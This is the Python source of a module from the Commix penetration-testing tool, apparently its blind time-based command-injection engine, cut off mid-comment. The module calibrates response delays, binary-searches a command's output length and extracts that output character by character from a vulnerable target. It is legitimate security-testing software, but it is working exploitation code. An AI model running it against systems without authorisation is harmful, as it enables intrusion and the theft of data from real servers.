#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import re
import os
import time
import string
import random
import threading
try:
  import concurrent.futures
  _THREADS_SUPPORTED = True
except ImportError:
  # "concurrent.futures" needs Python 3.2+; fall back to serial on Python 2.
  _THREADS_SUPPORTED = False
from src.core.parse import cmdline as menu
from src.utils import settings
from src.utils import har
from src.utils import logs
from src.utils import progress
from src.core.requests import requests
from src.core.requests import stability
from src.utils import common
from src.core.controller import checks
from src.core.controller import execution
from src.utils import session_handler
from src.thirdparty.six.moves import urllib as _urllib
from src.thirdparty.six.moves import html_parser as _html_parser

"""
Stop the thread pool with the work still queued cancelled.
"""
def _stop_executor(executor, futures, wait):
  # One by one, since 'cancel_futures' only arrived with Python 3.9.
  for future in futures:
    future.cancel()
  executor.shutdown(wait=wait)

"""
Abort the thread pool on SystemExit; KeyboardInterrupt is handled by the caller.
"""
def _abort_executor(executor, exc, futures=()):
  _stop_executor(executor, futures, wait=False)
  # The traffic so far is kept as the report is, the process ending right below.
  har.write()
  logs.finalize_report(exc.code if isinstance(exc.code, int) else 0)
  os._exit(exc.code if isinstance(exc.code, int) else 0)

"""
The main time-realative command injection exploitation.
"""
"""
How many output positions a time-related retrieval resolves at once.
"""
def retrieval_concurrency():
  if settings.THREADS > 1 and _THREADS_SUPPORTED and settings.THREADED_TIME_RETRIEVAL_CHOICE is not False:
    return settings.THREADS
  return 1

"""
What a Windows command wrote, as it was read off the file it wrote it to byte by byte: with the
carriage returns of its line breaks and the break the shell ends the output on, which every other
technique hands back without.
"""
def as_written(text):
  return text.replace(settings.END_LINE.CR, "").rstrip(settings.END_LINE.LF)

# Retrieve a command's output from a target that answers only by how long it takes.
def time_related_injection(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique):

  payloads = execution.select_payloads_module(technique)

  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd, previous_cmd = execution.windows_transform_cmd(cmd, technique, interpreter)

  reads_raw_bytes = settings.TARGET_OS == settings.OS.WINDOWS and technique == settings.INJECTION_TECHNIQUE.TIME_BASED and not interpreter

  def _as_written(text):
    return as_written(text) if reads_raw_bytes else text

  if menu.options.file_write or menu.options.reg_read or menu.options.reg_add or menu.options.reg_del:
    minlen = 0
  else:
    minlen = 1

  if settings.CALIBRATED_TIMESEC is not None:
    timesec = settings.CALIBRATED_TIMESEC

  found_chars = False
  # The command is written into the output file, so a deletion an earlier run recorded no longer holds.
  session_handler.mark_file_written(url, technique, vuln_parameter, http_request_method)
  # Retrieving a user command's output is exploitation, even when the finding was resumed.
  settings.DETECTION_PHASE = False
  settings.EXPLOITATION_PHASE = True
  settings.INCOMPLETE_OUTPUT = False
  # No payload measures an output there, so none is sent for one.
  if settings.TARGET_OS != settings.OS.WINDOWS and not menu.options.eval_sink and checks.blind_retrieval_unavailable(separator):
    checks.output_unavailable_notice(vuln_parameter, timed=True)
    return 0, ""
  # Warn about network load once before the first command that needs it.
  checks.time_related_attaks_msg()
  checks.warm_up_response_baseline(url, http_request_method)

  if settings.EXPLOITATION_PHASE and settings.ADJUST_TIME_DELAY_CHOICE is None:
    msg = "Do you want " + settings.APPLICATION + " to try to optimize the value(s) for delay responses (option '--time-sec')? [Y/n] "
    settings.ADJUST_TIME_DELAY_CHOICE = common.read_input(msg, default="Y", check_batch=True) in settings.CHOICE_YES

  # An interrupted prior run's partial value carries an already-confirmed length.
  _stored_partial = None
  if not menu.options.ignore_session and settings.RESUME_PARTIAL_OUTPUT:
    _candidate = session_handler.export_stored_cmd(url, cmd, vuln_parameter)
    if _candidate is not None and _candidate.startswith(settings.PARTIAL_VALUE_MARKER):
      _stored_partial = _candidate
  _cached_length = None
  if _stored_partial is not None:
    try:
      _cached_length = int(_stored_partial[len(settings.PARTIAL_VALUE_MARKER):].split(":", 1)[0])
    except ValueError:
      _cached_length = None

  # The length and character payloads read their value off a PowerShell on the target, and its
  # first launch is served cold - tens of seconds, where every one after it costs about a second.
  # Measured, that start reads as a delay the payload never asked for, and recorded, it widens the
  # model every later comparison is judged against. Paid once here, before either can happen.
  def _warm_up_target_shell():
    if settings.TARGET_OS != settings.OS.WINDOWS:
      return
    safe_candidate = settings.UNREACHABLE_OUTPUT_LENGTH
    if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
      probe = payloads.get_length(separator, cmd, safe_candidate, timesec, http_request_method)
    else:
      probe = payloads.cmd_execution(separator, cmd, safe_candidate, OUTPUT_TEXTFILE, timesec, http_request_method)
    if not probe:
      return
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "Warming up the target's shell, so that its first start is not measured."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    try:
      requests.perform_injection(prefix, suffix, whitespace, probe, vuln_parameter, http_request_method, url)
    except KeyboardInterrupt:
      checks.handle_exploitation_interrupt(filename, url)
    except Exception:
      pass

  # Sample how long the target takes to answer when nothing is asking it to wait.
  def _warm_up_baseline(announce=True):
    # With '--disable-stats' a probe is read against the delay it asked for and nothing else, so
    # neither model is consulted and neither is worth the requests that fill it.
    if menu.options.disable_stats:
      return
    fan_out = retrieval_concurrency()
    # A model of responses asked for one at a time says nothing about how the target answers while
    # it is serving several: those take longer, and every one of them then reads as a delay the
    # payload never asked for - which is how a character resolves to a value above the real one.
    # Sampled again here, the way every probe after it is sent.
    if fan_out > 1 and not settings.CONCURRENT_BASELINE:
      settings.CONCURRENT_BASELINE = True
      del settings.RESPONSE_TIMES[:]
      # The verdict on lagging was read off the other model, so it is read again off this one.
      settings.LAGGING_CHECKED = False
    # What a probe costs is a property of the command being asked, so the previous one's sample is
    # dropped rather than left to answer for this one.
    del settings.PROBE_RESPONSE_TIMES[:]
    # Each model is filled from its own kind of request: the probes below cannot stand in for plain
    # ones, and pooling them is what lifts the threshold above the delay it is meant to catch.
    # Left open, so that the dots below carry on under the same line rather than a second warning
    # being written over the first and both of them claiming to be done.
    announced = checks.warm_up_response_baseline(url, http_request_method, close=False)
    if len(settings.PROBE_RESPONSE_TIMES) < settings.MIN_PROBE_RESPONSES:
      # Silent where the caller has just said what it is taking the model again for: the dots
      # carry on under that line instead of repeating it.
      if announce and not announced:
        # Named for the model it is filling: this one is taken from the payload's own shape, and a
        # line reading the same as the one before it looks like the same work being done twice.
        warn_msg = settings.TIMING_PAYLOAD_BASELINE_MSG
        warn_msg += "." if settings.VERBOSITY_LEVEL != 0 else ", please wait..."
        # The open line says what is being tested, so it is closed rather than written over - and
        # this one is left open in its turn, for the dots below to be counted off on it.
        settings.close_progress_line()
        settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_warning_msg(warn_msg))

      # One sample, taken with a condition that cannot hold, so no delay is asked for.
      def _probe():
        safe_candidate = settings.UNREACHABLE_OUTPUT_LENGTH
        if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
          probe = payloads.get_length(separator, cmd, safe_candidate, timesec, http_request_method)
        else:
          probe = payloads.cmd_execution(separator, cmd, safe_candidate, OUTPUT_TEXTFILE, timesec, http_request_method)
        exec_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, probe, vuln_parameter, http_request_method, url)
        checks.record_probe_response_time(exec_time)
        # Skip dots in verbose mode; payload debug lines already show progress.
        if settings.VERBOSITY_LEVEL == 0:
          settings.print_data_to_stdout(".")

      # Bounded, and the workers' own failures are re-raised: nothing waits on their results
      # otherwise, so a probe that raises every time leaves this asking the target forever.
      probe_rounds = 0
      max_probe_rounds = settings.MIN_PROBE_RESPONSES * 2
      while len(settings.PROBE_RESPONSE_TIMES) < settings.MIN_PROBE_RESPONSES and probe_rounds < max_probe_rounds:
        probe_rounds += 1
        try:
          if fan_out > 1:
            with concurrent.futures.ThreadPoolExecutor(max_workers=fan_out) as executor:
              for future in [executor.submit(_probe) for _ in range(fan_out)]:
                future.result()
          else:
            _probe()
        except KeyboardInterrupt:
          checks.handle_exploitation_interrupt(filename, url)
      if settings.VERBOSITY_LEVEL == 0:
        settings.print_data_to_stdout(" (done)")
    elif announced and settings.VERBOSITY_LEVEL == 0:
      # Nothing more to sample, but the line the warm-up opened is still waiting to be closed.
      settings.print_data_to_stdout(" (done)")

  # Note a target that has started answering late of its own accord.
  def _check_lagging():
    nonlocal length_suspect, lagging_detected
    if checks.check_lagging():
      length_suspect = lagging_detected = True

  # A delay the target's own answers already take is no delay at all - both come back late and the
  # comparison behind them cannot be read either way. Raised to clear the model before the first
  # measurement, rather than after a search has spent its requests on answers that all look alike.
  # Under '--threads' this is what the concurrency costs: several requests at once are served
  # slower than one, so the delay that told them apart on a quiet target no longer does.
  # The next delay to try after an answer could not be read: the measured requirement where that is
  # higher than a single step, since a payload whose own work varies by seconds is never caught up
  # with one second at a time.
  def _escalated_delay(current):
    needed = _needed_delay()
    stepped = current + settings.TIME_DELAY_STEP
    return max(stepped, needed) if needed is not None else stepped

  # The delay that would stand above the target's own answers, as the model has them so far.
  def _needed_delay():
    # Read against the delay already asked for, the way every other caller of this reads it - the
    # margin a jittery baseline adds is capped at a fraction of it, so a target slow enough to need
    # raising the delay at all does not also drive the raise itself arbitrarily far past that need.
    threshold = checks.current_delay_threshold(timesec)
    return None if threshold is None else int(threshold) + 1 + settings.TIME_DELAY_STEP

  # Give up the concurrency and take the model again without it, so that what follows is judged
  # against the way the requests are now sent.
  def _fall_back_to_single_thread(reason):
    warn_msg = reason + " Continuing with a single thread"
    warn_msg += "." if settings.VERBOSITY_LEVEL != 0 else ", please wait..."
    # Whatever was printed last is ended first: the carriage return below returns to the start of
    # the line, and would otherwise write this message over it. Left open after that, so the dots of
    # the model being taken again carry on under this line.
    settings.close_progress_line()
    settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_warning_msg(warn_msg))
    settings.THREADED_TIME_RETRIEVAL_CHOICE = False
    settings.CONCURRENT_BASELINE = False
    del settings.RESPONSE_TIMES[:]
    settings.LAGGING_CHECKED = False
    _warm_up_baseline(announce=False)

  # Raise the delay until it stands clear of the target's own response times.
  def _raise_delay_above_baseline():
    nonlocal timesec
    needed = _needed_delay()
    if needed is None or needed <= timesec:
      return
    # Every probe of every character would pay that longer delay, which is more than the threads
    # save - so where they are what made the answers slow, they go instead of the delay growing.
    if retrieval_concurrency() > 1:
      _fall_back_to_single_thread("Concurrent requests would need a longer delay on every probe.")
      needed = _needed_delay()
      if needed is None or needed <= timesec:
        return
    timesec = settings.CALIBRATED_TIMESEC = needed
    warn_msg = "Raising the time delay to " + str(timesec) + " second" + ("s" if timesec > 1 else "")
    warn_msg += ", so that it stands above the target's own response times."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

  # Guard timesec so concurrent payloads use the same value for sending and validation.
  timesec_lock = threading.Lock()

  delay_candidates = [0] * settings.TIME_DELAY_CANDIDATES
  # Lower the delay again where the target has been answering promptly all along.
  def _adjust_time_delay(exec_time, lower_limit):
    nonlocal timesec
    # Never while several requests are in flight. The limit behind this is measured on answers that
    # were not held back, while most of the probes around them are - and a request that waits its
    # turn behind those comes back as late as one that was delayed on purpose. Lowered on the
    # strength of the quick answers, the delay stops standing out from the slow ones at all.
    # Read as the requests are actually being sent, not as '--threads' asked for them: a run that
    # has already dropped to a single thread sends them one at a time, and left reading the option
    # the delay it raised to clear the baseline was never lowered again.
    if retrieval_concurrency() > 1:
      return
    if settings.ADJUST_TIME_DELAY_DISABLED or settings.ADJUST_TIME_DELAY_CHOICE is False:
      return
    # Never below the floor 'time_related_timesec()' holds every other caller to, or the
    # delay is shortened past the point the payload's own cost can be told apart from it.
    candidate = max(settings.TIME_DELAY_STEP + int(round(lower_limit)), checks.min_safe_timesec())
    with timesec_lock:
      delay_candidates.insert(0, candidate)
      del delay_candidates[settings.TIME_DELAY_CANDIDATES:]
      if len(set(delay_candidates)) == 1 and candidate < timesec:
        if exec_time / (1.0 * timesec / candidate) > settings.MIN_VALID_DELAYED_RESPONSE:
          timesec = settings.CALIBRATED_TIMESEC = candidate
          info_msg = "Adjusting time delay to " + str(timesec) + " second" + ("s" if timesec > 1 else "") + " due to good response times."
          settings.print_data_to_stdout(settings.print_info_msg(info_msg))

  # Track clean runs to resume auto-adjustment after a raised delay.
  def _note_validation_result(retried):
    with timesec_lock:
      if retried:
        settings.VALIDATION_RUN = 0
        return
      settings.VALIDATION_RUN += 1
      if settings.ADJUST_TIME_DELAY_DISABLED and settings.VALIDATION_RUN > settings.VALID_TIME_CHARS_RUN_THRESHOLD:
        settings.ADJUST_TIME_DELAY_DISABLED = False
        if settings.VERBOSITY_LEVEL != 0:
          debug_msg = "Turning back on the time delay auto-adjustment mechanism."
          settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

  length_suspect = False
  lagging_detected = False

  # Measure once with retries and the shared adaptive delay model for both techniques.
  def _measure_length(payload):
    nonlocal length_suspect
    exec_time = 0
    errors_before = settings.VISIBLE_CONNECTION_ERRORS
    for attempt in range(5):
      before = stability.requests_sent()
      exec_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
      if not stability.request_was_retried(before):
        break
    if settings.VISIBLE_CONNECTION_ERRORS != errors_before:
      length_suspect = True
    decision = checks.time_related_shell(exec_time, timesec)
    if not decision:
      checks.record_probe_response_time(exec_time)
    else:
      lower_limit = checks.current_delay_threshold(timesec)
      if lower_limit is not None:
        _adjust_time_delay(exec_time, lower_limit)
    return decision

  # Told apart by the difference between a condition that must hold and one that cannot, rather
  # than by a threshold: the payload's own work counts for seconds of its own on a slow target.
  # Where the two are indistinguishable, every comparison reads as true and the search would settle
  # on '--maxlen' and then extract that many characters of noise.
  def _oracle_holds(rounds=settings.FALSE_POSITIVE_RETRIES):
    # How long the target takes to answer a question about the output's length.
    def _probe_time(candidate):
      if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
        probe = payloads.get_length(separator, cmd, candidate, timesec, http_request_method)
      else:
        probe = payloads.cmd_execution(separator, cmd, candidate, OUTPUT_TEXTFILE, timesec, http_request_method)
      if not probe:
        return None
      # No progress dot of its own: this runs before the retrieval line is printed, where a dot
      # would sit on its own under the last prompt.
      exec_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, probe, vuln_parameter, http_request_method, url)
      return exec_time

    impossible = settings.UNREACHABLE_OUTPUT_LENGTH
    cannot_hold = must_hold = None
    for _ in range(rounds):
      try:
        cannot_hold = _probe_time(impossible)
        must_hold = _probe_time(int(minlen))
      except KeyboardInterrupt:
        # Asked again from the top: a round that was interrupted has nothing of its own to compare,
        # and what the round before it timed says nothing about this one.
        checks.handle_exploitation_interrupt(filename, url)
        cannot_hold = must_hold = None
        continue
      if cannot_hold is None or must_hold is None:
        return True
      checks.record_probe_response_time(cannot_hold)
      if must_hold - cannot_hold >= checks.injected_delay(timesec) / 2.0:
        return True
    return False

  """
  Whether the target still delays for a condition that holds whatever the command answered.

  Asked only once the oracle has failed, and it separates the two reasons it can fail: a delay that
  no longer stands out from the target's own answers, and a command whose output is empty - where
  every question about the length of that output is correctly answered "no".
  """
  def _delay_still_observable():
    probe = payloads.condition_check(separator, "1 -eq 1", timesec, http_request_method)
    if not probe:
      return None
    try:
      exec_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, probe, vuln_parameter, http_request_method, url)
    except KeyboardInterrupt:
      checks.handle_exploitation_interrupt(filename, url)
      return None
    return checks.time_related_shell(exec_time, timesec)

  # Whether the length can be asked about without a '<', where the target waits for a condition written without one.
  def _comparison_changed():
    if settings.COMPARED_BY_DIVISION or technique != settings.INJECTION_TECHNIQUE.TIME_BASED or interpreter or \
       menu.options.eval_sink or settings.TARGET_OS == settings.OS.WINDOWS:
      return False
    settings.COMPARED_BY_DIVISION = True
    settings.COMPARED_BY_DIVISION = _oracle_holds(rounds=1)
    return settings.COMPARED_BY_DIVISION

  # Whether the answers can still be told apart while several requests are in flight - asked of the
  # target rather than inferred from a model of it. One probe whose condition cannot hold, and so
  # cannot ask for a delay, is sent alongside the others that do ask for one: if even that one comes
  # back looking late, then so does everything the retrieval is about to compare. Every round has to
  # be told apart, because a retrieval makes thousands of those comparisons and reads a character
  # wrong on any one of them. Returns how late such an answer was, or None where none of them were.
  def _confounded_by_threads(workers):
    impossible = settings.UNREACHABLE_OUTPUT_LENGTH
    if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
      quick = payloads.get_length(separator, cmd, impossible, timesec, http_request_method)
      slow = payloads.get_length(separator, cmd, int(minlen), timesec, http_request_method)
    else:
      quick = payloads.cmd_execution(separator, cmd, impossible, OUTPUT_TEXTFILE, timesec, http_request_method)
      slow = payloads.cmd_execution(separator, cmd, int(minlen), OUTPUT_TEXTFILE, timesec, http_request_method)
    if not quick or not slow:
      return None

    # One request whose only purpose is to occupy the target while another is timed.
    def _hold_answer_back():
      # The point of these is the load they put on the target, not what they come back with.
      threading.current_thread().commix_suppress_output = True
      try:
        requests.perform_injection(prefix, suffix, whitespace, slow, vuln_parameter, http_request_method, url)
      except Exception:
        pass

    exec_time = 0
    for _ in range(settings.FALSE_POSITIVE_RETRIES):
      try:
        with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as executor:
          for _ in range(workers - 1):
            executor.submit(_hold_answer_back)
          exec_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, quick, vuln_parameter, http_request_method, url)
      except KeyboardInterrupt:
        checks.handle_exploitation_interrupt(filename, url)
      if checks.time_related_shell(exec_time, timesec):
        return exec_time
    return None

  # Raising the delay instead would cost every probe of every character what the concurrency saves.
  def _drop_threads_if_timing_unsafe():
    workers = retrieval_concurrency()
    if workers <= 1 or not _THREADS_SUPPORTED:
      return
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "Checking whether answers can still be told apart with " + str(workers)
      debug_msg += " requests in flight."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    exec_time = _confounded_by_threads(workers)
    if exec_time is None:
      return
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "An answer that asked for no delay still took " + str(round(exec_time, 1))
      debug_msg += " seconds while " + str(workers - 1) + " other request"
      debug_msg += ("s" if workers > 2 else "") + " waited on the target."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    _fall_back_to_single_thread("Concurrent requests make every answer look delayed on this target.")

  _warm_up_target_shell()
  _warm_up_baseline()
  _drop_threads_if_timing_unsafe()
  _check_lagging()
  _raise_delay_above_baseline()

  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Checking that a delayed answer can be told apart from an ordinary one."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

  answers_told_apart = _oracle_holds()
  if not answers_told_apart:
    delay_observable = _delay_still_observable()
    answers_told_apart = bool(delay_observable) and _comparison_changed()
    if answers_told_apart:
      _drop_threads_if_timing_unsafe()
  if not answers_told_apart:
    if delay_observable:
      # The delay is there for a condition that does not ask about the output, and gone for every
      # one that does - so the command answered nothing, and there is no length to look for.
      err_msg = "The '" + str(cmd) + "' command produced no output on the target."
    else:
      err_msg = "Delayed and ordinary answers cannot be told apart, so the output length cannot be "
      err_msg += "measured. Try a higher '--time-sec'"
      if retrieval_concurrency() > 1:
        err_msg += ", fewer '--threads'"
      err_msg += ", or a less loaded network."
    settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_critical_msg(err_msg))
    return 0, ""

  # Close the warm-up dots line before starting a new spinner line.
  settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)

  output_length = None
  if _cached_length is not None:
    output_length = _cached_length
    found_chars = True
    if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and not interpreter:
      # Convert leftover raw file output to decimal before extraction starts.
      payload = payloads.cmd_execution(separator, cmd, output_length, OUTPUT_TEXTFILE, timesec, http_request_method)
      _measure_length(payload)
    info_msg = "Reusing the previously retrieved output length: " + str(output_length)
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  else:
    info_msg = "Retrieving the length of execution output"
    if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and OUTPUT_TEXTFILE:
      info_msg += " from file '" + OUTPUT_TEXTFILE + "'"
    info_msg += "." if settings.VERBOSITY_LEVEL != 0 else ", please wait..."
    settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(info_msg))

    if not (technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and interpreter):
      # Binary search the output length, mirroring _bisect_once() below.
      def _length_delayed(candidate):
        if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
          if interpreter:
            payload = payloads.get_length_alter_interpreter(separator, cmd, candidate, timesec, http_request_method)
          else:
            payload = payloads.get_length(separator, cmd, candidate, timesec, http_request_method)
        else:
          payload = payloads.cmd_execution(separator, cmd, candidate, OUTPUT_TEXTFILE, timesec, http_request_method)
        return _measure_length(payload)

      """
      One wrong answer sends the search into the wrong half, so a step is worth confirming - but
      only where a wrong answer is on the cards. Until the timing has actually been seen to wobble,
      a second probe of a step costs another whole delay to be told what the first one said, and
      the answer the search settles on is re-checked afterwards either way. Once jitter has been
      seen, every step is answered twice, and a third time to break a tie.
      """
      def _length_delayed_confirmed(candidate):
        first = _length_delayed(candidate)
        # One dot for the step, however many of the up-to-three questions above it took to answer -
        # a caller reading the dot count as the search's own size would otherwise see a step that
        # needed confirming cost three times what an identical, uncontested one cost.
        if settings.VERBOSITY_LEVEL == 0:
          settings.print_data_to_stdout(".")
        if not settings.JITTER_SEEN:
          return first
        if first == _length_delayed(candidate):
          return first
        return _length_delayed(candidate)

      # Find the length of the output, by bracketing it and then halving the bracket.
      def _bisect_length():
        # Each question keeps the interrupt handling the rest of this search has, and the searching
        # itself is the shared one - the same halving the ordinals are found with, over lengths.
        def _asks(candidate):
          while True:
            try:
              return _length_delayed_confirmed(candidate)
            except KeyboardInterrupt:
              checks.handle_exploitation_interrupt(filename, url)
        return resolved_length(_asks, minlen)

      output_length = _bisect_length()

      if output_length is not None:
        # Whether a length is the answer: it must hold, and the next one up must not.
        def _boundary_holds(candidate):
          if not _length_delayed(candidate):
            return False
          # The next length up must not hold. Without that negative half, a target that answers
          # late whatever it is asked has its upper bound accepted as the answer.
          if _length_delayed(candidate + 1):
            return False
          return True

        # Read the length back a second way, where the technique can be asked for it directly.
        def _exact_length_confirmed(candidate):
          if technique != settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
            return True
          payload = payloads.cmd_execution(separator, cmd, candidate, OUTPUT_TEXTFILE, timesec, http_request_method, operator="-eq")
          return _measure_length(payload)

        """
        Best-of-3 vote once jitter has been seen, for a stronger guarantee. A single pass is enough
        while the timing is clean: it already asks in both directions, and a wobble would have to
        fall the right way twice over to be mistaken for an answer.
        """
        def _validate_boundary(candidate):
          if settings.JITTER_SEEN:
            votes = [_boundary_holds(candidate) for _ in range(3)]
            same_mechanism_ok = votes.count(True) >= 2
          else:
            same_mechanism_ok = _boundary_holds(candidate)
          result = same_mechanism_ok and _exact_length_confirmed(candidate)
          # One dot for the validation attempt, whatever it cost internally to reach.
          if settings.VERBOSITY_LEVEL == 0:
            settings.print_data_to_stdout(".")
          return result

        revalidations = 0
        original_timesec = timesec
        while True:
          try:
            validated = _validate_boundary(output_length)
          except KeyboardInterrupt:
            checks.handle_exploitation_interrupt(filename, url)
            continue
          if validated:
            break
          was_jittery = settings.JITTER_SEEN
          settings.JITTER_SEEN = True
          settings.ADJUST_TIME_DELAY_DISABLED = True
          max_revalidations = settings.MAX_LENGTH_REVALIDATIONS * (3 if was_jittery else 1)
          if revalidations >= max_revalidations:
            length_suspect = True
            timesec = settings.CALIBRATED_TIMESEC = original_timesec
            break
          revalidations += 1
          settings.print_data_to_stdout(settings.print_error_msg("Invalid length detected. Retrying.."))
          if settings.ADJUST_TIME_DELAY_CHOICE is not False:
            timesec = settings.CALIBRATED_TIMESEC = _escalated_delay(timesec)
            warn_msg = "Increasing time delay to " + str(timesec) + " second" + ("s" if timesec > 1 else "") + "."
            settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
          output_length = _bisect_length()
          if output_length is None:
            length_suspect = True
            # Put the delay back, the way exhausting the retries above does: it was raised for a
            # search that has now given up, and left raised every later command pays it.
            timesec = settings.CALIBRATED_TIMESEC = original_timesec
            break
        _note_validation_result(revalidations > 0)

      if output_length is not None:
        found_chars = True
        if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
          _length_delayed(output_length)
    else:
      # Experimental interpreter path only - its oracle is still exact-match, not bisectable.
      # Up to and including the limit: '--maxlen' is how much this run is willing to read, which is
      # a length it is willing to read rather than one short of it.
      for candidate_length in range(int(minlen), int(maxlen) + 1):
        payload = payloads.cmd_execution_alter_interpreter(separator, cmd, candidate_length, OUTPUT_TEXTFILE, timesec, http_request_method)
        found = _measure_length(payload)
        if settings.VERBOSITY_LEVEL == 0:
          settings.print_data_to_stdout(".")
        if found:
          output_length = candidate_length
          found_chars = True
          break

    if settings.VERBOSITY_LEVEL == 0 and found_chars:
      settings.print_data_to_stdout(" (done)")

  if length_suspect:
    warn_msg = "The detected output length may be unreliable due to connection instability. Consider re-running to confirm it."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

  """
  What the run was willing to read, applied to the reading - after the length has been settled and
  confirmed, so what is announced is what will actually be read.

  The length is found on its own now, so an output past that limit is known to be past it rather
  than guessed at a bound: the first characters of a length said outright, instead of a shorter
  output that reads like a whole one.
  """
  # The length as measured, before the read limit below is applied to it - what a partial result is
  # recorded against, so a later run given a higher '--maxlen' is not held to this run's limit.
  full_output_length = output_length
  if found_chars is True and output_length is not None and int(output_length) > int(maxlen):
    settings.INCOMPLETE_OUTPUT = True
    warn_msg = "The output is " + str(int(output_length)) + " characters long, and this run reads "
    warn_msg += str(int(maxlen)) + " of them. Re-run with a higher '--maxlen' to read the rest of it."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    output_length = int(maxlen)

  if _cached_length is None and found_chars is True and output_length > 1:
    info_msg = "Retrieved: " + str(output_length)
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))

  # Every character costs its own requests, so a long output is worth confirming first.
  if found_chars is True and output_length > settings.LARGE_OUTPUT_THRESHOLD:
    workers = retrieval_concurrency()
    message = "The output is " + str(output_length) + " characters long and is recovered "
    message += "one character at a time" if workers == 1 else str(workers) + " characters at a time"
    message += ". Do you want to retrieve it? [Y/n] "
    if common.read_input(message, default="Y", check_batch=True) not in settings.CHOICE_YES:
      warn_msg = "Skipping the retrieval of " + str(output_length) + " characters."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      return 0, ""

  # Proceed with the next (injection) step!
  if found_chars is True :
    if settings.TARGET_OS == settings.OS.WINDOWS:
      cmd = previous_cmd
    num_of_chars = output_length + 1
    check_start = 0
    check_end = 0
    check_start = time.time()
    output = []
    # Position -> resolved ordinal (>= 0), shared by both loops; -1 marks "attempted, no delay found".
    UNRESOLVED_POSITION = -1
    results_by_position = {}
    failed_positions = set()
    if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
      base_progress_msg = "Retrieving the execution output."
    else:
      base_progress_msg = "Retrieving the execution output from file '" + OUTPUT_TEXTFILE + "'."
    if settings.VERBOSITY_LEVEL == 0 :
      info_msg = base_progress_msg.rstrip(".") + ": "
    else:
      info_msg = base_progress_msg + settings.END_LINE.LF
    # Skip when resuming; _load_partial_progress() prints the resume header and progress line.
    if output_length > 1 and _cached_length is None:
      settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(info_msg))

    eta_bar = progress.ProgressBar(maxvalue=output_length) if menu.options.eta else None

    observed_chars = set()
    observed_count = [0]
    char_frequency = {}
    observed_chars_lock = threading.Lock()

    # Renders positions resolved so far, order-independent: "_" not attempted, "?" no delay found.
    def _render_output_so_far():
      furthest = 0
      chars = []
      for pos in range(1, output_length + 1):
        ascii_char = results_by_position.get(pos)
        if ascii_char == UNRESOLVED_POSITION:
          chars.append(settings.UNRESOLVED_CHAR)
          furthest = pos
        elif ascii_char is not None:
          ch = chr(ascii_char)
          chars.append(ch if ch.isprintable() else " ")
          furthest = pos
        else:
          chars.append("_")
      return checks.progress_display_text(chars, furthest, output_length)

    # Rewrite the progress line with the characters resolved so far.
    def _print_progress():
      # Asked for as an estimate rather than as the text: how much is left, and how long it will take.
      if eta_bar is not None:
        eta_bar.progress(sum(1 for _pos in range(1, output_length + 1) if results_by_position.get(_pos) is not None))
        return
      if settings.VERBOSITY_LEVEL == 0:
        progress_msg = base_progress_msg.rstrip(".") + ": " + _render_output_so_far()
        settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(progress_msg))

    # Pre-populates results_by_position from an interrupted prior run's partial value.
    def _load_partial_progress():
      if _stored_partial is None:
        return
      body = _stored_partial[len(settings.PARTIAL_VALUE_MARKER):]
      try:
        stored_length, pairs = body.split(":", 1)
        # Against the length as measured rather than as read: a run reading fewer of them is reading
        # the same output, and the positions past this run's limit are not among the ones it reads.
        if int(stored_length) != full_output_length:
          return
        for pair in pairs.split(","):
          if not pair:
            continue
          pos_str, ord_str = pair.split("=")
          if int(pos_str) <= output_length:
            results_by_position[int(pos_str)] = int(ord_str)
      except ValueError:
        return
      if results_by_position:
        info_msg = "Resuming the previously interrupted extraction (" + str(len(results_by_position)) + "/" + str(output_length) + " character(s) already retrieved)."
        settings.print_data_to_stdout(settings.print_info_msg(info_msg))
        _print_progress()

    # Persists progress so far, partial unless every position is done - called
